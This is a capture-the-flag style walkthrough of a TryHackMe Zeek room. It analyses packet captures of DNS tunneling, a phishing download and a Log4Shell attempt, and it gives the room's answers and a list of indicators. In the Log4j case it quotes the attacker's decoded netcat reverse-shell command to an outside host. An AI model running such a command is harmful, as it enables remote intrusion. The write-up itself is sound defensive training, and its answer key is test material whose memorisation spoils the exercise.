# TryHackMe: Zeek Exercises

> **Private notes.** Contains answers and a full walkthrough. Do not publish while the room is active.

| | |
|---|---|
| Room | [Zeek Exercises](https://tryhackme.com/room/zeekbroexercises) |
| Difficulty | Medium |
| Focus | Network traffic analysis |
| Tools | Zeek, zeek-cut, grep/sort/uniq/cut/rev, VirusTotal, CyberChef |

## Overview

Three alerts, each with a packet capture. For each one, the goal is to collect artefacts that confirm the alert is a true positive.

| Case | Alert | Key evidence |
|---|---|---|
| 1 | Anomalous DNS Activity | 6,893 queries under one base domain, with long hex subdomains |
| 2 | Phishing Attempt | A Word document with VBA and an `.exe` downloaded over HTTP |
| 3 | Log4J Exploitation Attempt | JNDI string, `.class` downloads, Base64-encoded commands |

---

## Case 1: Anomalous DNS Activity

### Setup

I processed the capture with Zeek to turn the packets into structured logs. `-r` reads a PCAP file and `-C` ignores invalid checksums.

```bash
zeek -Cr dns-tunneling.pcap
```

![Zeek output logs](images/dns-01-zeek-run.png)

### Q1. How many DNS records are linked to the IPv6 address?

`AAAA` records hold IPv6 addresses, so I extracted the query type name from `dns.log` and counted the matching lines.

```bash
cat dns.log | zeek-cut qtype_name | grep -in "AAAA" | wc -l
```

![AAAA record count](images/dns-02-aaaa-count.png)

**Answer:** `320`

### Q2. What is the longest connection duration?

I extracted the `duration` field from `conn.log` and sorted it numerically, which places the largest value at the bottom.

```bash
cat conn.log | zeek-cut duration | sort -n
```

![Sorted connection durations](images/dns-03-longest-duration.png)

**Answer:** `9.420791`

### Q3. How many unique domains were queried?

My first attempt counted every unique query:

```bash
cat dns.log | zeek-cut query | sort | uniq -c | less -S
```

![Raw unique queries](images/dns-04-raw-queries.png)

This was not useful. Every hex-encoded subdomain of `cisco-update.com` counted as a separate entry, which hid the real number of domains.

To group them, I needed to keep only the last two labels of each name. `cut` counts fields from the left, so I reversed each line with `rev` first:

![Reversed query names](images/dns-05-reversed.png)

Then I kept the first two dot-separated fields (`cut -d '.' -f 1-2`), reversed the text back, and counted:

```bash
cat dns.log | zeek-cut query | rev | cut -d '.' -f 1-2 | rev | sort | uniq -c
```

![Base domain counts](images/dns-06-base-domains.png)

| Queries | Base domain |
|---:|---|
| 6,893 | `cisco-update[.]com` |
| 284 | `rhodes.edu` |
| 47 | `ubuntu.com` |
| 11 | `in-addr.arpa` |
| 10 | `ip6.arpa` |
| 2 | `_tcp.local` |

**Answer:** `6`

### Q4. Which source host is behind the abnormal queries?

The question points to `conn.log`, but `dns.log` shows the query names next to the IP addresses, so I filtered it there.

```bash
cat dns.log | zeek-cut id.orig_h id.resp_h query | grep -i "cisco-update.com"
```

![Source host of the queries](images/dns-07-source-host.png)

**Answer:** `10.20.57.3`

### Conclusion

**True positive.** The displayed results show `10.20.57.3` sending queries with long, changing hex subdomains of `cisco-update[.]com` to `10.10.2.21`. That domain accounts for about 95% of the counted queries, a pattern consistent with DNS tunneling.

---

## Case 2: Phishing Attempt

### Setup

I ran Zeek with two scripts from the exercise folder:

- `hash-demo.zeek` loads `frameworks/files/hash-all-files` to hash transferred files.
- `file-extract-demo.zeek` saves transferred files to `extract_files/`.

```bash
zeek -Cr phishing.pcap hash-demo.zeek file-extract-demo.zeek
```

![Logs and extracted files folder](images/phish-01-zeek-run.png)

### Q1. What is the suspicious source address?

Phishing often delivers files, so I started with `files.log` to see what was transferred and between which hosts.

```bash
cat files.log | zeek-cut fuid tx_hosts rx_hosts conn_uids mime_type sha256 extracted | column -t
```

![files.log summary](images/phish-02-files-log.png)

`10.6.27.102` received a Word document and a Windows executable from `107.180.50.162`. The `sha256` column is empty (`-`), so I used MD5 for the lookups later.

**Answer:** `10[.]6[.]27[.]102`

This is the internal host that requested the files. The server that delivered them is `107[.]180[.]50[.]162`.

### Q2. Which domain were the malicious files downloaded from?

I filtered `http.log` by the suspicious host.

```bash
cat http.log | grep -i "10.6.27.102" | column -t | nl | less -S
```

![HTTP requests from the host](images/phish-03-http-log.png)

The document and `knr.exe` came from the same domain, about 9 seconds apart. The other request, to `www.msftncsi.com`, is a Windows connectivity check.

**Answer:** `smart-fax[.]com`

### Q3. What kind of file is associated with the malicious document?

I took the MD5 hashes from `files.log`.

```bash
cat files.log | zeek-cut tx_hosts rx_hosts conn_uids mime_type filename md5 extracted | column -t | nl | less -S
```

![MD5 hashes](images/phish-04-md5.png)

I searched the document's MD5 on VirusTotal and checked **Relations → Bundled Files**.

![VBA file inside the document](images/phish-05-vt-vba.png)

**Answer:** `VBA`

### Q4. What is the file name of the extracted `.exe` on VirusTotal?

First, I identified the type of each extracted file.

```bash
cd extract_files
file * | nl
```

![Extracted file types](images/phish-06-file-types.png)

Zeek's extracted file names follow this pattern, shown here for the executable (`extract-1561667899.060086-HTTP-FOghls3WpIjKpvXaEl`):

| Part | Meaning |
|---|---|
| `extract` | File extracted by Zeek |
| `1561667899.060086` | Unix timestamp |
| `HTTP` | Transfer protocol |
| `FOghls3WpIjKpvXaEl` | Zeek file ID (`fuid`) |

I went back to the log folder and searched for that file ID to link the file to its log entries and hashes.

```bash
cd ..
grep -rin FOghls3WpIjKpvXaEl * | column -t | less -S
```

![Log entries for the file ID](images/phish-07-grep-fuid.png)

![Hashes of the executable](images/phish-08-grep-hashes.png)

I then looked up the MD5 on VirusTotal.

![VirusTotal details](images/phish-09-vt-details.png)

**Answer:** `PleaseWaitWindow.exe`

VirusTotal flagged it as malicious (49–50 of 70 vendors across my two screenshots), with the threat label `trojan.netwiredrc/babar`.

![VirusTotal detections](images/phish-10-vt-detection.png)

### Q5. Which domain does the `.exe` contact?

On VirusTotal, I opened **Behavior → Network Communication → DNS Resolutions**.

![DNS resolutions](images/phish-11-vt-dns.png)

The sandbox resolved `dunlop[.]hopto[.]org`, a dynamic DNS name that also matched an Emerging Threats rule.

**Answer:** `hopto[.]org`

### Q6. What is the request name of the downloaded `.exe`?

The same `grep` search already returns the matching `http.log` entry. Scrolling right shows the requested URI.

![Request for knr.exe](images/phish-12-knr.png)

**Answer:** `knr.exe`

### Conclusion

**True positive.** `10.6.27.102` downloaded a Word document containing VBA, then a malicious executable, from `smart-fax[.]com`. The order suggests a macro-based infection chain, although these logs alone do not prove that the macro triggered the second download.

---

## Case 3: Log4J Exploitation Attempt

### Q1. How many signature hits are there?

I ran the capture with the detection script.

```bash
zeek -Cr log4shell.pcapng detection-log4j.zeek
```

![Zeek run with Log4j detection](images/log4j-01-zeek-run.png)

Zeek log files contain header lines starting with `#`, so I excluded them before counting. A plain `wc -l` returned 12, while the real number of entries is 3.

```bash
grep -v '^#' signatures.log | wc -l
```

![Signature hit count](images/log4j-02-signature-count.png)

**Answer:** `3`

### Q2. Which tool was used for scanning?

```bash
cat http.log | zeek-cut id.orig_h id.resp_h method host uri user_agent orig_mime_types resp_mime_types
```

![Nmap Scripting Engine user agent](images/log4j-03-nmap.png)

The user agent identifies the Nmap Scripting Engine, with requests from `172.17.0.1` to `172.17.0.2:8080`.

**Answer:** `nmap`

### Q3. What is the extension of the exploit file?

```bash
cat http.log | zeek-cut id.orig_h id.resp_h method host uri user_agent orig_mime_types resp_mime_types | column -t | nl | less -S
```

![Java class downloads](images/log4j-04-class-files.png)

`172.17.0.2` (Java 1.8.0_181) requested three `Exploit*.class` files from `192.168.56.102:443`. The same view shows a `${jndi:ldap://...}` string in a user agent field, the typical Log4Shell injection pattern.

**Answer:** `.class`

### Q4. What is the name of the created file?

```bash
cat log4j.log | zeek-cut http_uri uri target_host target_port method | column -t | nl | less -S
```

![Base64 commands](images/log4j-05-base64.png)

I decoded the Base64 value with CyberChef (**From Base64**).

![Decoded command](images/log4j-06-cyberchef.png)

All three values decode as follows:

| # | Decoded command | Purpose |
|---|---|---|
| 1 | `touch /tmp/pwned` | Create a marker file |
| 2 | `which nc > /tmp/pwned` | Check for netcat and save its path |
| 3 | `nc 192[.]168[.]56[.]102 80 -e /bin/sh -vvv` | Attempt a reverse shell |

**Answer:** `pwned`

### Conclusion

**True positive.** The traffic shows Nmap scanning, JNDI strings, Java class downloads from `192[.]168[.]56[.]102`, and encoded commands including a reverse shell attempt. The logs reviewed here do not confirm that the shell connected.

---

## Indicators of Compromise

| Case | Type | Indicator |
|---|---|---|
| DNS | Domain | `cisco-update[.]com` |
| DNS | Source host | `10[.]20[.]57[.]3` |
| Phishing | Affected host | `10[.]6[.]27[.]102` |
| Phishing | Delivery server | `107[.]180[.]50[.]162` |
| Phishing | Domain | `smart-fax[.]com` |
| Phishing | Contacted domain | `dunlop[.]hopto[.]org` |
| Phishing | Document MD5 | `b5243ec1df7d1d5304189e7db2744128` |
| Phishing | `knr.exe` MD5 | `cc28e40b46237ab6d5282199ef78c464` |
| Phishing | `knr.exe` SHA-1 | `0d5c820002cf93384016bd4a2628dcc5101211f4` |
| Phishing | `knr.exe` SHA-256 | `749e161661290e8a2d190b1a66469744127bc25bf46e5d0c6f2e835f4b92db18` |
| Log4j | Attacker server | `192[.]168[.]56[.]102` (ports 389, 443) |

## Lessons Learned

- Grouping DNS queries by base domain exposes patterns that a raw unique count hides.
- A Zeek file ID (`fuid`) links an extracted file to its entries in other logs.
- Header lines must be excluded when counting Zeek log entries.
- Checking which hashes are actually present in `files.log` matters before an external lookup.
